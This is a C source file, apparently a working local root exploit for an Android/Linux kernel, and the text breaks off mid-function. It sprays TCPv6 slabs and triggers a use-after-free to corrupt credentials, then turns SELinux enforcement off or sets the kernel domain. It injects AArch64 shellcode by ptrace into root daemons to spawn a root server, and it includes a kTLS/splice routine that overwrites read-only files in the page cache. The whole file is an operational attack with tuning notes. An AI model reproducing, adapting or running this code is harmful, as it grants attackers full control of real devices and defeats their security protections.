#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <elf.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ipc.h>
#include <sys/mman.h>
#include <sys/msg.h>
#include <sys/ptrace.h>
#include <sys/resource.h>
#include <sys/select.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "ic_uar466_target.h"

#ifndef SYS_setfsuid
#define SYS_setfsuid 151
#endif

#define CC_TRIGGER_COUNT 1500
#define CC_FLUSH_COUNT 420
#define CC_TRIGGER_INTERVAL_US 1500
#define CC_HOLE_RCU_WAIT_MS 60
#define CC_POST_RESERVE_WAIT_MS 40
#define CC_LATE_PRESSURE_MIB 220
#define CC_ORDER0_CHARGE_MIB 128
#define CC_CLAIM_MIB 512
#define CC_CHILD_STACK (32U * 1024U)
#define CC_ROOT_HELPER_MODE 04711
#define CC_MAX_ATTEMPTS 6
#define CC_VICTIM_WAVE 1
#define CC_BOOT_ID_PATH "/proc/sys/kernel/random/boot_id"
#define CC_MARKER_PATH "/data/local/tmp/u466.rooted"
#define CC_SOCK_PATH "/data/local/tmp/u466.sock"

struct cc_profile {
	int victims;
	int hole_multiplier;
	int headroom_mib;
};

static const struct cc_profile cc_attempts[CC_MAX_ATTEMPTS] = {
	{ 14000, 4, 700 },
	{ 16000, 3, 750 },
	{ 12000, 8, 700 },
	{ 14000, 4, 700 },
	{ 16000, 3, 750 },
	{ 12000, 8, 700 },
};

/* pre-spray: fill every partial TCPv6 slab so the trigger sockets land in
 * fresh, all-ours slabs — only those can empty completely and hand their
 * pages to the allocator (stale objects in mixed slabs pin them forever,
 * which is why every previous attempt produced zero write-visibility) */
#define CC_SPRAY_COUNT 600

struct cc_shared {
	atomic_int victims_pinned;
	atomic_int victims_ready;
	atomic_int credential_round_phase;
	atomic_int credential_allocations_completed;
	atomic_int probe_gate;
	atomic_int chain_done;
	atomic_int chain_errno;
	atomic_int chain_armed;
	atomic_int root_read_ok;
	atomic_int winner_pid;
	atomic_int stop;
	atomic_int id_zero_rounds;
	atomic_int finish_state;
};

static struct cc_shared *g_shared;
static char g_self_path[PATH_MAX];

static void cc_become_root_shell(void);

static void cc_sleep_us(long us)
{
	struct timespec ts = { .tv_sec = us / 1000000L,
			       .tv_nsec = (us % 1000000L) * 1000L };

	nanosleep(&ts, NULL);
}

static int cc_pin_cpu(int cpu)
{
	cpu_set_t set;

	CPU_ZERO(&set);
	CPU_SET(cpu % CC_TARGET_CPUS, &set);
	return sched_setaffinity(0, sizeof(set), &set);
}

static void *cc_pressure_alloc(size_t bytes)
{
	char *map = mmap(NULL, bytes, PROT_READ | PROT_WRITE,
			 MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);

	if (map == MAP_FAILED)
		return NULL;
	madvise(map, bytes, MADV_NOHUGEPAGE);
	memset(map, 0x41, bytes);
	return map;
}


static void cc_trig_err(const char *step)
{
	fprintf(stderr, "[u466] trig step %s: %s\n", step, strerror(errno));
}

static int cc_make_trigger(uint16_t port, int *parent_fd, int *child2_fd)
{
	struct sockaddr_in6 addr6;
	struct sockaddr_in addr4;
	struct sockaddr unspec = { .sa_family = AF_UNSPEC };
	socklen_t len = sizeof(addr4);
	int one = 1;
	int zero = 0;
	int family = AF_INET;
	int lfd = -1, cfd = -1, sfd = -1, wfd = -1, s2fd = -1;

	lfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (lfd < 0) {
		cc_trig_err("socket6");
		return -1;
	}
	setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	setsockopt(lfd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero));
	memset(&addr6, 0, sizeof(addr6));
	addr6.sin6_family = AF_INET6;
	/* wildcard + V6ONLY=0: must accept the AF_INET client below so the
	 * accepted child gets an ipv4-mapped peer address — IPV6_ADDRFORM
	 * rejects anything not v4-mapped (EADDRNOTAVAIL, kernel
	 * ipv6_sockglue.c) and the original PoC/probe use a mapped child */
	addr6.sin6_addr = in6addr_any;
	addr6.sin6_port = htons(port);
	if (bind(lfd, (struct sockaddr *)&addr6, sizeof(addr6))) {
		cc_trig_err("bind6");
		goto fail;
	}
	if (listen(lfd, 4)) {
		cc_trig_err("listen6");
		goto fail;
	}
	{
		struct sockaddr_in a4;

		memset(&a4, 0, sizeof(a4));
		a4.sin_family = AF_INET;
		a4.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
		a4.sin_port = htons(port);
		cfd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
		if (cfd < 0) {
			cc_trig_err("socket4-c");
			goto fail;
		}
		if (connect(cfd, (struct sockaddr *)&a4, sizeof(a4))) {
			cc_trig_err("connect4-c");
			goto fail;
		}
	}
	sfd = accept(lfd, NULL, NULL);
	if (sfd < 0) {
		cc_trig_err("accept1");
		goto fail;
	}
	if (setsockopt(sfd, IPPROTO_IPV6, IPV6_ADDRFORM, &family,
		       sizeof(family))) {
		cc_trig_err("addrform");
		goto fail;
	}
	if (connect(sfd, &unspec, sizeof(unspec)) && errno != EAFNOSUPPORT &&
	    errno != EINVAL) {
		cc_trig_err("unspec");
		goto fail;
	}
	setsockopt(sfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	memset(&addr4, 0, sizeof(addr4));
	addr4.sin_family = AF_INET;
	addr4.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	addr4.sin_port = 0; /* ephemeral: listener still owns `port` on v4 */
	if (bind(sfd, (struct sockaddr *)&addr4, sizeof(addr4))) {
		cc_trig_err("bind4");
		goto fail;
	}
	if (listen(sfd, 4)) {
		cc_trig_err("listen4");
		goto fail;
	}
	len = sizeof(addr4);
	if (getsockname(sfd, (struct sockaddr *)&addr4, &len)) {
		cc_trig_err("getsockname4");
		goto fail;
	}
	wfd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (wfd < 0) {
		cc_trig_err("socket4");
		goto fail;
	}
	if (connect(wfd, (struct sockaddr *)&addr4, sizeof(addr4))) {
		cc_trig_err("connect4");
		goto fail;
	}
	s2fd = accept(sfd, NULL, NULL);
	if (s2fd < 0) {
		cc_trig_err("accept2");
		goto fail;
	}
	{
		/* linger0: RST instead of FIN — without this the accepted
		 * child outlives its peer (wfd is closed right below), sits
		 * in LAST_ACK as a TCP orphan, and its destructor — the one
		 * that performs the UAF write — only runs after the FIN
		 * retransmit timer (tens of seconds), long past our scans */
		struct linger lg = { .l_onoff = 1, .l_linger = 0 };

		(void)setsockopt(wfd, SOL_SOCKET, SO_LINGER, &lg, sizeof(lg));
		(void)setsockopt(s2fd, SOL_SOCKET, SO_LINGER, &lg, sizeof(lg));
	}
	close(wfd);
	close(cfd);
	/* close the v6 listener: its port must be reusable on the next
	 * attempt, and leaking it would exhaust RLIMIT_NOFILE */
	close(lfd);
	*parent_fd = sfd;
	*child2_fd = s2fd;
	return 0;
fail:
	if (wfd >= 0)
		close(wfd);
	if (s2fd >= 0)
		close(s2fd);
	if (sfd >= 0)
		close(sfd);
	if (cfd >= 0)
		close(cfd);
	if (lfd >= 0)
		close(lfd);
	return -1;
}

struct cc_victim_arg {
	int index;
	atomic_int ready;
	atomic_int release_first;
	atomic_int stop;
	atomic_int won;
	int tid;
};

static int cc_cred_alloc(void)
{
	uid_t uid = getuid();
	gid_t gid = getgid();

	if (setresuid(uid, uid, uid))
		return errno;
	if (setresgid(gid, gid, gid))
		return errno;
	return 0;
}

/*
 * Detection note (this port): the original cc_root_file_readable()/cc_cred_hit()
 * are UNSAFE here.  The UAF double-NULL can land on cred+128 (user/user_ns),
 * and any uid-mapping syscall (setfsuid/getuid/status-read as self) would
 * dereference a NULL user_namespace and panic the kernel.  Winner detection
 * is therefore done by the main thread cross-reading
 * /proc/self/task/<tid>/status, where the namespace comes from the *reader's*
 * cred (always valid) while the uid values come from the target thread.
 */

static int cc_selinux_enforcing(void)
{
	char buffer[8];
	int fd = open(CC_SELINUX_ENFORCE_PATH, O_RDONLY | O_CLOEXEC);
	ssize_t got;

	if (fd < 0)
		return 0;
	got = read(fd, buffer, sizeof(buffer));
	close(fd);
	return got > 0 && buffer[0] == '1';
}

static int cc_selinux_relax(void)
{
	int fd = open(CC_SELINUX_ENFORCE_PATH, O_WRONLY | O_CLOEXEC);

	if (fd < 0)
		return -errno;
	if (write(fd, "0", 1) != 1) {
		close(fd);
		return -errno;
	}
	close(fd);
	return 0;
}

static int cc_selinux_set_domain(void)
{
	int fd = open(CC_SELINUX_ATTR_PATH, O_WRONLY | O_CLOEXEC);

	if (fd < 0)
		return -errno;
	if (write(fd, "u:r:kernel:s0", 13) != 13) {
		close(fd);
		return -errno;
	}
	close(fd);
	return 0;
}

static int cc_selinux_read_domain(char *out, size_t size)
{
	int fd = open(CC_SELINUX_ATTR_PATH, O_RDONLY | O_CLOEXEC);
	ssize_t got;

	if (fd < 0)
		return -errno;
	got = read(fd, out, size - 1);
	close(fd);
	if (got <= 0)
		return -EIO;
	out[got] = 0;
	return 0;
}

static int cc_selinux_post(void)
{
	char dom[128];
	int relaxed = 0;

	if (!cc_selinux_enforcing())
		return 0;
	if (cc_selinux_relax() == 0)
		relaxed = 1;
	if (!relaxed && cc_selinux_set_domain() == 0)
		relaxed = 1;
	(void)cc_selinux_read_domain(dom, sizeof(dom));
	return relaxed;
}

/*
 * Winner detection.
 *
 * The main thread cross-reads /proc/self/task/<tid>/status for each victim.
 * The uid *values* come from the target thread's cred while the namespace used
 * for conversion comes from the reader's own cred (seq->file->f_cred), which is
 * never corrupted.  This is the only uid query that is safe when some victim
 * creds have a NULL user_namespace (cred+128 slot hits).
 *
 * Only the cred+0 slot write (usage+uid zeroed, gid+suid zeroed) can make the
 * reported uid 0, and that slot leaves user_ns intact — so a winner found this
 * way can safely call setresuid()/setresgid().
 */
static int cc_status_uid(pid_t tid, uid_t *out)
{
	char path[64];
	char buf[512];
	char *p;
	int fd;
	ssize_t n;

	if (snprintf(path, sizeof(path), "/proc/%d/status",
		     (int)tid) >= (int)sizeof(path))
		return -1;
	fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	buf[n] = 0;
	p = strstr(buf, "Uid:");
	if (!p)
		return -1;
	p += 4;
	while (*p == '\t' || *p == ' ')
		p++;
	*out = (uid_t)strtoul(p, NULL, 10);
	return 0;
}

static int cc_find_winner(struct cc_victim_arg *victims, int created)
{
	int i;

	for (i = 0; i < created; i++) {
		uid_t u = (uid_t)-1;

		if (victims[i].tid <= 0)
			continue;
		if (cc_status_uid((pid_t)victims[i].tid, &u) == 0 && u == 0)
			return i;
	}
	return -1;
}

/*
 * Ptrace finish.
 *
 * This kernel has CONFIG_STATIC_USERMODEHELPER_PATH="" (every usermode helper
 * is a no-op) and every writable mount is nosuid, while the shell's bounding
 * set is 0xc0 — so neither uevent_helper, core_pattern, binfmt_misc nor a
 * setuid binary can ever yield full capabilities.  The only remaining route to
 * full root is to inherit them from an already-running uid0 daemon: we attach
 * with ptrace (no YAMA on this kernel; uid/gid match after the cred hit), run
 * a tiny fork+exec stub inside it, and the forked child — which keeps the
 * daemon's full bounding set and effective capabilities — execs this binary in
 * "rootserver" mode.
 */
struct cc_pt_regs {
	uint64_t regs[31];
	uint64_t sp;
	uint64_t pc;
	uint64_t pstate;
};

static int cc_pt_getregs(pid_t pid, struct cc_pt_regs *r)
{
	struct iovec iov = { .iov_base = r, .iov_len = sizeof(*r) };

	return ptrace(PTRACE_GETREGSET, pid, (void *)(uintptr_t)NT_PRSTATUS, &iov);
}

static int cc_pt_setregs(pid_t pid, const struct cc_pt_regs *r)
{
	struct iovec iov = { .iov_base = (void *)(uintptr_t)r, .iov_len = sizeof(*r) };

	return ptrace(PTRACE_SETREGSET, pid, (void *)(uintptr_t)NT_PRSTATUS, &iov);
}

/*
 * Shellcode layout (all little-endian AArch64, position independent, absolute
 * addresses patched in by the caller):
 *
 *   idx 0..5   fork via clone(SIGCHLD,0); parent traps with brk #0
 *   idx 6..19  child: execve(payload, {payload, "rootserver", NULL}, NULL)
 *   +80        payload path string
 *   +104       "rootserver"
 *   +120       argv[] = { path, "rootserver", NULL }
 */
#define CC_SC_CODE_INSNS 20
#define CC_SC_PATH_OFF   (CC_SC_CODE_INSNS * 4)          /* 80  */
#define CC_SC_ARG1_OFF   (CC_SC_PATH_OFF + 24)           /* 104 */
#define CC_SC_ARGV_OFF   (CC_SC_ARG1_OFF + 16)           /* 120 */
#define CC_SC_TOTAL      (CC_SC_ARGV_OFF + 24)           /* 144 */

static void cc_sc_mov_imm(unsigned int *p, int reg, uint64_t val)
{
	p[0] = 0xD2800000U | ((uint32_t)(val & 0xffffU) << 5) | (uint32_t)reg;
	p[1] = 0xF2A00000U | ((uint32_t)((val >> 16) & 0xffffU) << 5) | (uint32_t)reg;
	p[2] = 0xF2C00000U | ((uint32_t)((val >> 32) & 0xffffU) << 5) | (uint32_t)reg;
	p[3] = 0xF2E00000U | ((uint32_t)((val >> 48) & 0xffffU) << 5) | (uint32_t)reg;
}

static int cc_build_sc(unsigned int *sc, size_t *sc_len, uint64_t a,
		       const char *payload)
{
	size_t plen = strlen(payload) + 1;
	uint64_t path_addr = a + CC_SC_PATH_OFF;
	uint64_t arg1_addr = a + CC_SC_ARG1_OFF;
	uint64_t argv_addr = a + CC_SC_ARGV_OFF;

	if (plen > 23)
		return -1;
	memset(sc, 0, CC_SC_TOTAL);
	/* clone(SIGCHLD=17, 0, 0, 0, 0) */
	sc[0] = 0xD2800220U;                 /* movz x0, #17        */
	sc[1] = 0xD2800001U;                 /* movz x1, #0         */
	sc[2] = 0xD2801B88U;                 /* movz x8, #220 clone */
	sc[3] = 0xD4000001U;                 /* svc #0              */
	sc[4] = 0xB4000040U;                 /* cbz x0, child (+2)  */
	sc[5] = 0xD4200000U;                 /* brk #0  (parent)    */
	/* child: execve(path, argv, NULL) */
	cc_sc_mov_imm(&sc[6], 0, path_addr);
	cc_sc_mov_imm(&sc[10], 1, argv_addr);
	sc[14] = 0xD2800002U;                /* movz x2, #0 (envp)  */
	sc[15] = 0xD2801BA8U;                /* movz x8, #221 execve*/
	sc[16] = 0xD4000001U;                /* svc #0              */
	sc[17] = 0xD2800FE0U;                /* movz x0, #127       */
	sc[18] = 0xD2800BC8U;                /* movz x8, #94 exit   */
	sc[19] = 0xD4000001U;                /* svc #0              */
	memcpy((char *)sc + CC_SC_PATH_OFF, payload, plen);
	memcpy((char *)sc + CC_SC_ARG1_OFF, "rootserver", 11);
	{
		uint64_t *argv = (uint64_t *)((char *)sc + CC_SC_ARGV_OFF);

		argv[0] = path_addr;
		argv[1] = arg1_addr;
		argv[2] = 0;
	}
	*sc_len = CC_SC_TOTAL;
	return 0;
}

static int cc_pick_code_addr(pid_t pid, uint64_t pc, uint64_t *out)
{
	char path[64];
	char line[512];
	FILE *f;
	int found = 0;
	uint64_t first_x = 0, first_x_end = 0;

	if (snprintf(path, sizeof(path), "/proc/%d/maps", (int)pid) >=
	    (int)sizeof(path))
		return -1;
	f = fopen(path, "r");
	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		uint64_t s, e;
		char perm[8];

		if (sscanf(line, "%lx-%lx %7s", &s, &e, perm) != 3)
			continue;
		if (perm[2] != 'x')
			continue;
		if (!first_x) {
			first_x = s;
			first_x_end = e;
		}
		if (pc >= s && pc + CC_SC_TOTAL + 16 <= e) {
			*out = pc;
			found = 1;
			break;
		}
	}
	fclose(f);
	if (!found) {
		if (!first_x || first_x_end < first_x + 0x40 + CC_SC_TOTAL + 16)
			return -1;
		*out = first_x + 0x40;
	}
	return 0;
}

/* returns: 0 injected+restored, -1 attach/ptrace failure, -2 target died,
 * -3 ran but never trapped (restored best effort) */
static int cc_ptrace_inject(pid_t pid, const char *payload)
{
	struct cc_pt_regs saved, modified;
	unsigned long words[(CC_SC_TOTAL + 7) / 8];
	unsigned int sc[(CC_SC_TOTAL + 3) / 4];
	size_t sc_len = 0;
	uint64_t a = 0;
	int i, nwords, st = 0;
	pid_t w = -1;

	if (ptrace(PTRACE_ATTACH, pid, NULL, NULL) < 0)
		return -1;
	for (i = 0; i < 200; i++) {
		w = waitpid(pid, &st, WNOHANG);
		if (w == pid)
			break;
		cc_sleep_us(10000);
	}
	if (w != pid) {
		(void)ptrace(PTRACE_DETACH, pid, NULL, NULL);
		return -1;
	}
	if (!WIFSTOPPED(st))
		return -2;
	if (cc_pt_getregs(pid, &saved) < 0) {
		(void)ptrace(PTRACE_DETACH, pid, NULL, NULL);
		return -1;
	}
	if (cc_pick_code_addr(pid, saved.pc, &a) < 0) {
		(void)ptrace(PTRACE_DETACH, pid, NULL, NULL);
		return -1;
	}
	if (cc_build_sc(sc, &sc_len, a, payload) < 0) {
		(void)ptrace(PTRACE_DETACH, pid, NULL, NULL);
		return -1;
	}
	nwords = (int)((sc_len + 7) / 8);
	for (i = 0; i < nwords; i++) {
		errno = 0;
		words[i] = ptrace(PTRACE_PEEKTEXT, pid,
				  (void *)(uintptr_t)(a + (uint64_t)i * 8),
				  NULL);
		if (errno) {
			(void)ptrace(PTRACE_DETACH, pid, NULL, NULL);
			return -1;
		}
	}
	for (i = 0; i < nwords; i++) {
		unsigned long packed =
			(unsigned long)sc[i * 2] |
			((unsigned long)sc[i * 2 + 1] << 32);

		if (ptrace(PTRACE_POKETEXT, pid,
			   (void *)(uintptr_t)(a + (uint64_t)i * 8),
			   (void *)packed) < 0) {
			(void)ptrace(PTRACE_DETACH, pid, NULL, NULL);
			return -1;
		}
	}
	modified = saved;
	modified.pc = a;
	if (cc_pt_setregs(pid, &modified) < 0) {
		for (i = 0; i < nwords; i++)
			(void)ptrace(PTRACE_POKETEXT, pid,
				     (void *)(uintptr_t)(a + (uint64_t)i * 8),
				     (void *)words[i]);
		(void)ptrace(PTRACE_DETACH, pid, NULL, NULL);
		return -1;
	}
	if (ptrace(PTRACE_CONT, pid, NULL, NULL) < 0) {
		for (i = 0; i < nwords; i++)
			(void)ptrace(PTRACE_POKETEXT, pid,
				     (void *)(uintptr_t)(a + (uint64_t)i * 8),
				     (void *)words[i]);
		(void)ptrace(PTRACE_DETACH, pid, NULL, NULL);
		return -1;
	}
	/* shellcode: fork; parent hits brk #0 -> SIGTRAP stop */
	w = -1;
	for (i = 0; i < 300; i++) {
		w = waitpid(pid, &st, WNOHANG);
		if (w == pid)
			break;
		cc_sleep_us(10000);
	}
	if (w != pid) {
		/* did not trap: force-stop, restore, resume */
		(void)kill(pid, SIGSTOP);
		for (i = 0; i < 100 && w != pid; i++) {
			w = waitpid(pid, &st, WNOHANG);
			if (w != pid)
				cc_sleep_us(10000);
		}
		for (i = 0; i < nwords; i++)
			(void)ptrace(PTRACE_POKETEXT, pid,
				     (void *)(uintptr_t)(a + (uint64_t)i * 8),
				     (void *)words[i]);
		(void)ptrace(PTRACE_DETACH, pid, NULL, (void *)(uintptr_t)SIGCONT);
		return -3;
	}
	if (!WIFSTOPPED(st) || WIFEXITED(st) || WIFSIGNALED(st))
		return -2;
	/* restore original bytes and registers, detach cleanly */
	for (i = 0; i < nwords; i++) {
		if (ptrace(PTRACE_POKETEXT, pid,
			   (void *)(uintptr_t)(a + (uint64_t)i * 8),
			   (void *)words[i]) < 0)
			break;
	}
	(void)cc_pt_setregs(pid, &saved);
	/* hand back any incidental signal; swallow only our own SIGTRAP */
	(void)ptrace(PTRACE_DETACH, pid, NULL,
		     (void *)(uintptr_t)(WSTOPSIG(st) == SIGTRAP ?
					 0 : WSTOPSIG(st)));
	return 0;
}


static int cc_target_rank(const char *comm)
{
	static const char *prefer[] = {
		"logdeflatsvr", "aptouch", "hinetmanager", "emcomd", NULL
	};
	int i;

	for (i = 0; prefer[i]; i++) {
		if (strncmp(comm, prefer[i], strlen(prefer[i])) == 0)
			return i;
	}
	return (int)(sizeof(prefer) / sizeof(prefer[0]));
}

/* Four uid (or gid) fields, all zero: needed for ptrace DAC. */
static int cc_four_fields_zero(const char *p)
{
	int f, all0 = 1;

	for (f = 0; f < 4; f++) {
		while (*p && *p != '\t' && *p != ' ')
			p++;
		while (*p == '\t' || *p == ' ')
			p++;
		if (strtoul(p, NULL, 10) != 0)
			all0 = 0;
	}
	return all0;
}

/*
 * Enumerate injectable daemons: uid0+gid0 (all four fields), full bounding
 * set, userspace (non-empty cmdline), not pid 1, not our own thread group.
 * Preferred (safest to crash) comms sort first.
 */
static int cc_collect_targets(pid_t *out, int cap)
{
	DIR *d = opendir("/proc");
	struct dirent *de;
	int n = 0, i, j;
	pid_t self = getpid();
	pid_t pids[64];
	int ranks[64];

	if (!d)
		return 0;
	while (n < cap && (de = readdir(d))) {
		/* status can exceed 1KB before CapBnd — read up to 4KB */
		char path[64], buf[4096];
		char *p;
		int fd;
		ssize_t got;
		pid_t pid;
		char comm[32];

		if (de->d_name[0] < '1' || de->d_name[0] > '9')
			continue;
		pid = (pid_t)atoi(de->d_name);
		if (pid <= 1 || pid == self)
			continue;
		if (snprintf(path, sizeof(path), "/proc/%s/status",
			     de->d_name) >= (int)sizeof(path))
			continue;
		fd = open(path, O_RDONLY | O_CLOEXEC);
		if (fd < 0)
			continue;
		got = read(fd, buf, sizeof(buf) - 1);
		close(fd);
		if (got <= 0)
			continue;
		buf[got] = 0;
		p = strstr(buf, "Tgid:");
		if (p && (pid_t)strtoul(p + 5, NULL, 10) == self)
			continue;
		p = strstr(buf, "Uid:");
		if (!p || !cc_four_fields_zero(p + 4))
			continue;
		p = strstr(buf, "Gid:");
		if (!p || !cc_four_fields_zero(p + 4))
			continue;
		p = strstr(buf, "CapBnd:");
		if (!p)
			continue;
		p += 7;
		while (*p == '\t' || *p == ' ')
			p++;
		if (strncmp(p, "000001ffffffffff", 16) != 0)
			continue;
		/* userspace only: non-empty cmdline */
		if (snprintf(path, sizeof(path), "/proc/%s/cmdline",
			     de->d_name) >= (int)sizeof(path))
			continue;
		fd = open(path, O_RDONLY | O_CLOEXEC);
		if (fd < 0)
			continue;
		got = read(fd, buf, 4);
		close(fd);
		if (got <= 0 || buf[0] == 0)
			continue;
		memset(comm, 0, sizeof(comm));
		if (snprintf(path, sizeof(path), "/proc/%s/comm",
			     de->d_name) < (int)sizeof(path)) {
			fd = open(path, O_RDONLY | O_CLOEXEC);
			if (fd >= 0) {
				got = read(fd, comm, sizeof(comm) - 1);
				close(fd);
				if (got > 0 && comm[got - 1] == '\n')
					comm[got - 1] = 0;
			}
		}
		pids[n] = pid;
		ranks[n] = cc_target_rank(comm);
		n++;
	}
	closedir(d);
	/* stable insertion sort by preference rank (n is small) */
	for (i = 1; i < n; i++) {
		pid_t pv = pids[i];
		int rv = ranks[i];

		for (j = i; j > 0 && ranks[j - 1] > rv; j--) {
			pids[j] = pids[j - 1];
			ranks[j] = ranks[j - 1];
		}
		pids[j] = pv;
		ranks[j] = rv;
	}
	memcpy(out, pids, sizeof(pid_t) * (size_t)n);
	return n;
}

static int cc_ptrace_finish(void)
{
	pid_t targets[64];
	int n, t, i;

	n = cc_collect_targets(targets, 64);
	for (t = 0; t < n; t++) {
		if (cc_ptrace_inject(targets[t], g_self_path) != 0)
			continue;
		for (i = 0; i < 250; i++) {
			if (access(CC_MARKER_PATH, R_OK) == 0)
				return 0;
			cc_sleep_us(10000);
		}
	}
	return -1;
}

/* ---- CVE-2026-145930 (DirtyWrap) page-cache write ---------------------- */
static volatile int dw_step;
static int dw_sock = -1;
static unsigned char dw_box[24];
static int dw_box_len;

static void *dw_sender(void *arg)
{
	(void)arg;
	for (;;) {
		int s = __atomic_load_n(&dw_step, __ATOMIC_ACQUIRE);

		if (s == 1) {
			(void)send(dw_sock, dw_box, 1, MSG_MORE);
			__atomic_store_n(&dw_step, 2, __ATOMIC_RELEASE);
		} else if (s == 3) {
			(void)send(dw_sock, dw_box, dw_box_len, MSG_MORE);
			__atomic_store_n(&dw_step, 4, __ATOMIC_RELEASE);
		} else {
			sched_yield();
		}
	}
	return NULL;
}

static long dw_first_diff(const unsigned char *a, const unsigned char *b,
			  long n)
{
	long i;

	for (i = 0; i < n; i++)
		if (a[i] != b[i])
			return i;
	return -1;
}

static int cc_dwrap(const char *tgt, const char *src, long off)
{
	int tfd, sfd, s, pr[2], spa[2], iter, deterministic = 1;
	struct sockaddr_in a;
	socklen_t al = sizeof(a);
	char info[40], drain[4096], zeros[16];
	struct stat st;
	unsigned char *pay, *cur;
	struct iovec iov;
	pthread_t th;
	long size, pos, n;
	ssize_t got;

	sfd = open(src, O_RDONLY);
	if (sfd < 0) {
		perror("dwrap:src");
		return 1;
	}
	if (fstat(sfd, &st) || st.st_size <= 0 || st.st_size > (1 << 20)) {
		fprintf(stderr, "dwrap: bad src size\n");
		return 1;
	}
	size = st.st_size;
	pay = malloc((size_t)size);
	cur = malloc((size_t)size);
	if (!pay || !cur)
		return 1;
	got = read(sfd, pay, (size_t)size);
	close(sfd);
	if (got != size) {
		fprintf(stderr, "dwrap: short read\n");
		return 1;
	}
	tfd = open(tgt, O_RDONLY);
	if (tfd < 0) {
		perror("dwrap:tgt");
		return 1;
	}

	/* kTLS socket: loopback self-connect + ULP + dummy TX crypto */
	s = socket(AF_INET, SOCK_STREAM, 0);
	if (s < 0) {
		perror("dwrap:socket");
		return 1;
	}
	memset(&a, 0, sizeof(a));
	a.sin_family = AF_INET;
	a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	if (bind(s, (struct sockaddr *)&a, sizeof(a)) != 0 ||
	    getsockname(s, (struct sockaddr *)&a, &al) != 0 ||
	    connect(s, (struct sockaddr *)&a, sizeof(a)) != 0) {
		perror("dwrap:self-connect");
		return 1;
	}
	if (setsockopt(s, 6, 31, "tls", 4) != 0) {
		fprintf(stderr, "dwrap: TCP_ULP: %s\n", strerror(errno));
		return 1;
	}
	memset(info, 0, sizeof(info));
	info[0] = 0x03;
	info[1] = 0x03;
	info[2] = 51;
	if (setsockopt(s, 282, 1, info, sizeof(info)) != 0) {
		fprintf(stderr, "dwrap: TLS_TX: %s\n", strerror(errno));
		return 1;
	}
	dw_sock = s;
	memset(zeros, 0, sizeof(zeros));

	if (pipe(pr) != 0 || socketpair(AF_UNIX, SOCK_STREAM, 0, spa) != 0) {
		perror("dwrap:pipe");
		return 1;
	}
	if (pthread_create(&th, NULL, dw_sender, NULL) != 0) {
		perror("dwrap:thread");
		return 1;
	}

	fprintf(stderr, "dwrap: writing %ld bytes at offset %ld into %s\n",
		size, off, tgt);

	for (iter = 0; iter < 20000; iter++) {
		long nxt, filler;

		got = pread(tfd, cur, (size_t)size, off);
		if (got != size) {
			fprintf(stderr, "dwrap: pread failed\n");
			return 1;
		}
		pos = dw_first_diff(pay, cur, size);
		if (pos < 0) {
			fprintf(stderr, "dwrap: VERIFIED after %d iterations\n",
				iter);
			return 0;
		}
		n = size - pos;
		if (n > 4096 - ((off + pos) & 4095))
			n = 4096 - ((off + pos) & 4095);

		if (deterministic) {
			if (lseek(tfd, off + pos, SEEK_SET) < 0)
				return 1;
			if (splice(tfd, NULL, pr[1], NULL, (size_t)n, 0) !=
			    n)
				goto no_progress;
			if (splice(pr[0], NULL, s, NULL, (size_t)n,
				   SPLICE_F_MORE) != n)
				goto no_progress;
			if (write(spa[0], zeros, 16) != 16)
				goto no_progress;
			if (splice(spa[1], NULL, pr[1], NULL, 16, 0) != 16)
				goto no_progress;
			if (splice(pr[0], NULL, s, NULL, 16, SPLICE_F_MORE) !=
			    16)
				goto no_progress;
			if (send(s, pay + pos, (size_t)n, MSG_MORE) != n)
				goto no_progress;
		} else {
			if (n > 15)
				n = 15;
			filler = 16 - n;
			dw_box[0] = 0x90;
			memcpy(dw_box + 1, pay + pos, (size_t)n);
			dw_box_len = (int)(n + 1);

			__atomic_store_n(&dw_step, 1, __ATOMIC_RELEASE);
			while (__atomic_load_n(&dw_step, __ATOMIC_ACQUIRE) != 2)
				sched_yield();
			if (write(spa[0], zeros, (size_t)filler) != filler)
				return 1;
			if (lseek(tfd, off + pos, SEEK_SET) < 0)
				return 1;
			if (splice(tfd, NULL, pr[1], NULL, (size_t)n, 0) != n)
				return 1;
			if (splice(spa[1], NULL, pr[1], NULL, (size_t)filler,
				   0) != (ssize_t)filler)
				return 1;
			iov.iov_base = zeros;
			iov.iov_len = 1;
			if (vmsplice(pr[1], &iov, 1, 0) != 1)
				return 1;
			__atomic_store_n(&dw_step, 3, __ATOMIC_RELEASE);
			while (__atomic_load_n(&dw_step, __ATOMIC_ACQUIRE) != 4)
				sched_yield();
			if (splice(pr[0], NULL, s, NULL,
				   (size_t)(n + filler + 1), 0) !=
			    (ssize_t)(n + filler + 1))
				return 1;
			__atomic_store_n(&dw_step, 0, __ATOMIC_RELEASE);
		}

		(void)send(s, "Z", 1, 0);
		(void)recv(s, drain, sizeof(drain), MSG_DONTWAIT);

		if (deterministic) {
			got = pread(tfd, cur, (size_t)size, off);
			nxt = (got == size) ? dw_first_diff(pay, cur, size)
					    : pos;
			if (nxt == pos) {
				fprintf(stderr,
					"dwrap: deterministic route no progress"
					" -> race route (kernel <6.5)\n");
				deterministic = 0;
			}
		}
		continue;
no_progress:
		if (deterministic) {
			fprintf(stderr,
				"dwrap: deterministic route failed -> race\n");
			deterministic = 0;
			continue;
